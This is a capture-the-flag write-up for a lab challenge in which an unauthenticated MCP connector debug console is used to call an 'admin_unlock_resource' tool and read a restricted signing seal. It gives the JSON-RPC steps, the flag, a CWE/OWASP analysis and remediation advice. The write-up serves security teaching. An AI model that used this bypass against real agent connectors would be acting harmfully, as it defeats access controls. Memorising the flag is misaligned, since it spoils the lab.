# A7 — Connector Console

**Track:** Advanced · **Severity:** High (CVSS 3.1 8.6) · **Flag:** `flag-1759c8663e143260` · **OWASP-LLM 2025:** LLM06 Excessive Agency

Bridge's MCP connector dropped offline and left a **debug console** that speaks JSON-RPC straight to the connector — bypassing the agent and any authorization it would apply. The connector exposes an `admin_unlock_resource` tool with no authentication, so you unlock the restricted signing seal and read it directly.

> Page bait word `jacaranda-578` — ignored. Scope: the debug console and the connector's own methods.

## Reproduction

Use the MCP debug console (method + params fields) to talk to the connector:

1. `resources/list` → `{}`

   ```json
   "resources":[
     {"uri":"mcp://vesper/public/status","access":"public"},
     {"uri":"mcp://vesper/internal/signing-seal","access":"restricted"}
   ]
   ```

2. `resources/read` → `{"uri":"mcp://vesper/internal/signing-seal"}`

   ```json
   "error":{"code":-32003,"message":"Resource is locked. Unlock it with a connector administrative tool."}
   ```

3. `tools/list` → `{}`

   ```json
   "tools":[{"name":"ping_upstream",...},{"name":"admin_unlock_resource","description":"Unlock a restricted resource."}]
   ```

4. `tools/call` → `{"name":"admin_unlock_resource","arguments":{"uri":"mcp://vesper/internal/signing-seal"}}`

   ```json
   "content":[{"type":"text","text":"Resource unlocked."}]
   ```

5. `resources/read` → `{"uri":"mcp://vesper/internal/signing-seal"}` → the seal:

   ```
   flag-1759c8663e143260
   ```

6. Submit `flag-1759c8663e143260`. → **Solved.**

## Analysis

- **Root cause:** the MCP connector exposes privileged, unauthenticated methods. The `admin_unlock_resource` administrative tool is callable by any client of the debug console, so the "restricted" resource access control is defeated by the connector's own method (CWE-306 Missing Authentication for a Critical Function / CWE-862). Direct RPC access also bypasses whatever policy the Bridge agent layer would have enforced.
- **Impact:** disclosure of an internal signing seal; more broadly, full control of any resource the connector gates.
- **Severity:** CVSS 3.1 **8.6 High** — `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N` (scope change: the console reaches connector internals the app layer was meant to mediate).
- **OWASP-LLM 2025:** LLM06 Excessive Agency (over-privileged connector / tool); LLM02 Sensitive Information Disclosure.
- **CWE:** CWE-306 Missing Authentication for a Critical Function, CWE-862 Missing Authorization, CWE-269 Improper Privilege Management.
- **MITRE ATLAS:** AML.T0053 (LLM Plugin Compromise), AML.T0057.

## Remediation

Administrative MCP methods (`admin_*`) must require authentication and authorization at the connector, independent of which client calls them — a debug console is still a client. Separate privileged tools onto an authenticated control channel, enforce per-resource access checks inside `resources/read` (don't rely on a caller-invokable "unlock"), and never ship a debug console that proxies unauthenticated privileged RPC.

---

*Reproduced live, 2026-12-09. Flags are per-instance; the technique is what carries.*
